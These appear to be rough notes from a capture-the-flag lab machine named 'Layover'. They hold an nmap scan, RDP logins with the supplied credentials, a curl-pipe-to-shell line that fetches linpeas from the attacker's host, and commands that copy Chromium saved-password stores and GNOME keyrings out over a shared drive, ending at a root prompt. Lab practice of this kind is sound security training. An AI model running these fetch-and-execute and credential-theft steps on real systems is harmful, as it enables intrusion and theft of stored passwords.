Layover machine

contractor / Contractor2026!

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 13:09 -0500
Warning: 10.129.247.82 giving up on port because retransmission cap hit (10).
Nmap scan report for layover.htb (10.129.247.82)
Host is up (0.17s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
3389/tcp open  ms-wbt-server Microsoft Terminal Service
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 2 hops
Service Info: OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

TRACEROUTE (using port 23/tcp)
HOP RTT       ADDRESS
1   178.71 ms 10.10.14.1
2   178.81 ms layover.htb (10.129.247.82)


xfreerdp /v:10.129.247.82 /u:contractor /p:'Contractor2026!' /cert:ignore


# From public github
curl -L http://10.10.14.214:8002/linpeas.sh | sh

# Copy the Chromium browser profile (contains saved passwords/credentials)
cp -r ~/.config/chromium ~/thinclient_drives/share/

# Copy the GNOME Keyrings (contains the decryption key for Chromium)
cp -r ~/.local/share/keyrings ~/thinclient_drives/share/


Contractor2026!

xfreerdp /v:10.129.211.233 /u:contractor /p:'***' /cert:ignore /dynamic-resolution

 xfreerdp /v:10.129.247.82 /u:contractor /p:'Contractor2026!' /cert:ignore /drive:share,$(pwd) /clipboard

iw dev
phy#3
	Interface wlan3
		ifindex 7
		wdev 0x300000001
		addr 02:00:00:00:03:00
		type managed
		txpower 20.00 dBm
		multicast TXQ:
			qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcoltx-bytes	tx-packets
			0	0	0	0	0	0	0	00
phy#2
	Unnamed/non-netdev interface
		wdev 0x200000002
		addr 42:00:00:00:02:00
		type P2P-device
		txpower 20.00 dBm
	Interface wlan2
		ifindex 6
		wdev 0x200000001
		addr 02:00:00:00:02:00
		type managed
		txpower 20.00 dBm
		multicast TXQ:
			qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcoltx-bytes	tx-packets
			0	0	0	0	0	0	0	00
root@airside-ws01:/home/contractor# 